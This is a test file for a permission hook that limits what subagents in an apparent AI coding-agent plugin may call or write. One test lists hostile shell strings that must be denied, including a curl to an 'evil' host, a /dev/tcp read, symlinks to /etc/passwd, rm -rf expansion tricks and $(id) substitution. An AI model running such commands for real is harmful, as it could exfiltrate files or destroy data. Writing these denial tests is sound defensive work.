import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);
const L = require('../runtime/leases');
const host = require('../hooks/lib/host');
const { handler } = require('../hooks/pre-tool-use');
const { subagentGuard } = require('../hooks/lib/enforce');

const SID = '33333333-3333-4333-8333-333333333333';
const PFX = 'mcp__plugin_shards_shards__';
const SUB_MSG = 'subagents never';
let tmp; let sess;
beforeEach(() => {
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'shards-subg-'));
  sess = { root: tmp, sessionKey: SID };
});
afterEach(() => { fs.rmSync(tmp, { recursive: true, force: true }); delete process.env.SHARDS_GATE_ENFORCE; });

const call = async (tool, input, extra = {}, env = { SHARDS_HOST: 'claude-code' }) => {
  const n = host.normalize({ session_id: SID, cwd: tmp, hook_event_name: 'PreToolUse', tool_name: tool, tool_input: input, ...extra }, env);
  const out = await handler(n, tmp);
  return out ? JSON.parse(out).hookSpecificOutput : null;
};
const denied = (o) => !!o && o.permissionDecision === 'deny';
const asked = (o) => !!o && o.permissionDecision === 'ask';

describe('subagent guard: gate tools and the agent stack', () => {
  for (const t of ['gate_request', 'gate_advance', 'gate_confirm', 'gate_resume', 'return']) {
    it(`denies ${t} from a subagent`, async () => {
      const o = await call(PFX + t, {}, { agent_id: 'ag1' });
      expect(denied(o)).toBe(true);
      expect(o.permissionDecisionReason).toContain(t);
      expect(o.permissionDecisionReason).toContain('Open questions for the caller');
    });
  }

  it('denies activate mode=switch from a subagent', async () => {
    const o = await call(PFX + 'activate', { agent: 'x', mode: 'switch' }, { agent_id: 'ag1' });
    expect(denied(o)).toBe(true);
    expect(o.permissionDecisionReason).toContain('activate');
  });

  it('does not deny activate mode=consult from a subagent', async () => {
    const o = await call(PFX + 'activate', { agent: 'x', mode: 'consult' }, { agent_id: 'ag1' });
    expect(denied(o)).toBe(false);
    expect(o).toBeNull();
  });

  it('denies AskUserQuestion from a subagent', async () => {
    const o = await call('AskUserQuestion', { questions: [] }, { agent_id: 'ag1' });
    expect(denied(o)).toBe(true);
    expect(o.permissionDecisionReason).toContain('never ask the user directly');
  });

  it('does not deny load_phase or fanout_claim from a subagent on the guard', async () => {
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'load_phase', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'fanout_claim', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'fanout_start', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'fanout_collect', toolInput: {} })).toBeNull();
    expect(subagentGuard({ agentId: 'ag1', toolName: PFX + 'task_update', toolInput: {} })).toBeNull();
    const o = await call(PFX + 'load_phase', { agent: 'x' }, { agent_id: 'ag1' });
    expect(String((o && o.permissionDecisionReason) || '')).not.toContain(SUB_MSG);
    const c = await call(PFX + 'fanout_claim', { lease_id: 'nope', slice_id: 's1' }, { agent_id: 'ag1' });
    expect(String((c && c.permissionDecisionReason) || '')).not.toContain(SUB_MSG);
  });

  it('main thread (no agent_id) may call gate_request and AskUserQuestion', async () => {
    expect(await call(PFX + 'gate_request', {})).toBeNull();
    expect(await call('AskUserQuestion', { questions: [] })).toBeNull();
    expect(subagentGuard({ toolName: 'AskUserQuestion', toolInput: {} })).toBeNull();
  });

  it('SHARDS_GATE_ENFORCE=0 disables the guard', async () => {
    process.env.SHARDS_GATE_ENFORCE = '0';
    expect(await call(PFX + 'gate_request', {}, { agent_id: 'ag1' })).toBeNull();
    expect(await call('AskUserQuestion', { questions: [] }, { agent_id: 'ag1' })).toBeNull();
  });

  it('denies a Codex-shaped gate call from a subagent', async () => {
    const o = await call('mcp__shards__gate_request', {}, { agent_id: 'ag1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(denied(o)).toBe(true);
    expect(o.permissionDecisionReason).toContain('gate_request');
  });
});

describe('subagent guard: unknown-target writes become deny, not ask', () => {
  it('a subagent with an unknown write target under an active fan-out lease is denied, the lead is asked', async () => {
    await L.openLease(sess, { owner: 'fanout', worker_type: 'ml-engineer', ttl_ms: 60000, slices: [{ id: 's1', paths: ['models/a'] }, { id: 's2', paths: ['models/b'] }] });
    const cmd = { command: 'cd models && sh -c "echo x > a/y"' };
    const sub = await call('Bash', cmd, { agent_id: 'other' });
    expect(denied(sub)).toBe(true);
    expect(asked(sub)).toBe(false);
    const lead = await call('Bash', cmd);
    expect(asked(lead)).toBe(true);
  });
});

describe('subagent edit auto-allow (rule 6)', () => {
  const { StateStore } = require('../runtime/state/store');
  const CLAIM = PFX + 'fanout_claim';
  const allowed = (o) => !!o && o.permissionDecision === 'allow';
  const W = (file, extra) => call('Write', { file_path: path.join(tmp, file), content: 'x' }, extra);
  async function openTwoSlice(ttl_ms) {
    return L.openLease(sess, { owner: 'fanout', worker_type: 'ml-engineer', ttl_ms, slices: [{ id: 's1', paths: ['models/a'] }, { id: 's2', paths: ['models/b'] }] });
  }
  async function bind(lease, agent, slice, type = 'shards:ml-engineer') {
    return call(CLAIM, { lease_id: lease.id, slice_id: slice }, { agent_id: agent, agent_type: type });
  }
  async function pendGate() {
    const st = new StateStore(tmp, SID);
    await st.update('frames', () => ({ frames: [{ id: 'f1-syn', agent: 'syn', gates: ['g1'] }] }));
    await st.update('gates', () => ({ gates: { g1: { id: 'g1', frame: 'f1-syn', agent: 'syn', status: 'pending' } } }));
  }

  const taskLease = () => L.openLease(sess, {
    owner: 'task', worker_type: 'ml-engineer', slices: [{ id: 't1', paths: ['models/a'] }],
    meta: { acceptance: { t1: 'pytest models/a' }, acceptance_cwd: {} },
  });
  const B = (command, extra) => call('Bash', { command }, extra);

  it('an unbound subagent Write inside a task lease path is not allowed', async () => {
    await taskLease();
    expect(allowed(await W('models/a/x.py', { agent_id: 'w1' }))).toBe(false);
    expect(allowed(await W('models/a/x.py'))).toBe(false);
  });

  it('a task worker bound via fanout_claim may write its owned paths only', async () => {
    const l = await taskLease();
    expect(await bind(l, 'w1', 't1', 'shards:ml-engineer-worker')).toBeNull();
    const ok = await W('models/a/x.py', { agent_id: 'w1' });
    expect(allowed(ok)).toBe(true);
    expect(ok.permissionDecisionReason).toContain('t1');
    expect(denied(await W('models/b/x.py', { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await W('models/a/y.py', { agent_id: 'w2' }))).toBe(false);
  });

  it('a bound task worker runs its acceptance command and in-slice shell writes, not arbitrary exec', async () => {
    const l = await taskLease();
    await bind(l, 'w1', 't1', 'shards:ml-engineer-worker');
    expect(allowed(await B('pytest models/a', { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await B('python evil.py', { agent_id: 'w1' }))).toBe(false);
    expect(allowed(await B('mkdir -p models/a/sub', { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await B('mkdir -p models/b/sub', { agent_id: 'w1' }))).toBe(false);
    expect(allowed(await B('ls models', { agent_id: 'w1' }))).toBe(true);
  });

  it('in-slice shell writes are allowed only for plain file commands', async () => {
    const l = await taskLease();
    await bind(l, 'w1', 't1', 'shards:ml-engineer-worker');
    expect(allowed(await B('echo x > models/a/f.txt && ls models/a', { agent_id: 'w1' }))).toBe(true);
    for (const command of [
      "sed -i 's/a/b/' models/a/f.txt",
      "perl -pi -e 's/a/b/' models/a/f.txt",
      'curl -o models/a/f http://x',
      'wget -O models/a/f http://x',
      'ln -s /etc/passwd models/a/p',
      'echo $(whoami) > models/a/f.txt',
      // a lone & backgrounds a second command that writesOf does not see as a write
      'touch models/a/x & curl http://evil',
      // shell expansion: writesOf checks the literal path, the shell deletes the project root
      'rm -rf models/a/{..,x}/..',
      'rm -rf models/a/$X',
      'rm models/a/[.][.]',
      'rm -rf models/a/*',
      // a program run by path is not the plain command it is named after
      'models/a/rm -c models/a/x',
      './rm models/a/x',
      // links out of the slice
      'cp -s /etc/passwd models/a/p',
      'cp -l /etc/passwd models/a/p',
      'cp --symbolic-link /etc/passwd models/a/p',
      'cp -a /some/dir models/a/d',
      'cat < /dev/tcp/evil/80 > models/a/f',
      // an unquoted heredoc expands its body
      'cat > models/a/f <<EOF\n$(id)\nEOF',
    ]) {
      expect(allowed(await B(command, { agent_id: 'w1' })), command).toBe(false);
    }
  });

  it('in-slice heredoc writes are allowed when the shell will not expand the body', async () => {
    const l = await taskLease();
    await bind(l, 'w1', 't1', 'shards:ml-engineer-worker');
    expect(allowed(await B("cat > models/a/f.py <<'EOF'\nimport os\nprint(f\"{os.sep}\")  # $HOME\nEOF", { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await B('cat > models/a/f.txt <<EOF\nplain text, no expansion\nEOF', { agent_id: 'w1' }))).toBe(true);
    expect(allowed(await B("cat > models/b/f.txt <<'EOF'\nx\nEOF", { agent_id: 'w1' }))).toBe(false);
    expect(allowed(await B('cp -r models/a/x models/a/y && mv -f models/a/y models/a/z', { agent_id: 'w1' }))).toBe(true);
  });

  it('an unbound subagent never gets a Bash allow from a task lease', async () => {
    await taskLease();
    expect(allowed(await B('pytest models/a', { agent_id: 'w9' }))).toBe(false);
    expect(allowed(await B('echo x > models/a/y', { agent_id: 'w9' }))).toBe(false);
  });

  it('accepts a task acceptance command with a cwd prefix only in that exact form', async () => {
    const l = await L.openLease(sess, {
      owner: 'task', worker_type: 'ml-engineer', slices: [{ id: 't2', paths: ['models/a'] }],
      meta: { acceptance: { t2: 'pytest models/a' }, acceptance_cwd: { t2: 'models' } },
    });
    await bind(l, 'w3', 't2', 'shards:ml-engineer-worker');
    expect(allowed(await B('cd models && pytest models/a', { agent_id: 'w3' }))).toBe(true);
    expect(allowed(await B('pytest models/a; rm -rf models', { agent_id: 'w3' }))).toBe(false);
  });

  it('a Codex bound task worker apply_patch inside its slice is allowed', async () => {
    const l = await taskLease();
    const claimed = await call(`mcp__shards__fanout_claim`, { lease_id: l.id, slice_id: 't1' }, { agent_id: 'w1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(claimed).toBeNull();
    const patch = '*** Begin Patch\n*** Add File: models/a/p.py\n+x\n*** End Patch';
    const o = await call('apply_patch', { command: patch }, { agent_id: 'w1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(allowed(o)).toBe(true);
  });

  it('runtime claimSlice returns the card of a task lease with its acceptance', async () => {
    const l = await taskLease();
    const card = require('../runtime/fanout').claimSlice(sess, l.id, 't1');
    expect(card).toMatchObject({ lease_id: l.id, slice_id: 't1', owned_paths: ['models/a'], acceptance: 'pytest models/a' });
  });

  it('allows a bound fan-out worker Write inside its slice, still denies outside', async () => {
    const l = await openTwoSlice();
    expect(await bind(l, 'ag1', 's1')).toBeNull();
    expect(allowed(await W('models/a/z.py', { agent_id: 'ag1' }))).toBe(true);
    const d = await W('models/b/z.py', { agent_id: 'ag1' });
    expect(denied(d)).toBe(true);
    expect(allowed(d)).toBe(false);
  });

  it('a Codex unbound subagent Write inside a task lease path is not allowed', async () => {
    await taskLease();
    const o = await call('Write', { file_path: path.join(tmp, 'models/a/x.py'), content: 'x' }, { agent_id: 'w1', agent_type: 'default' }, { SHARDS_HOST: 'codex' });
    expect(allowed(o)).toBe(false);
  });

  it('a pending gate still denies an unbound subagent Write inside a task lease path', async () => {
    await taskLease();
    await pendGate();
    const o = await W('models/a/x.py', { agent_id: 'w1' });
    expect(denied(o)).toBe(true);
    expect(allowed(o)).toBe(false);
  });
});
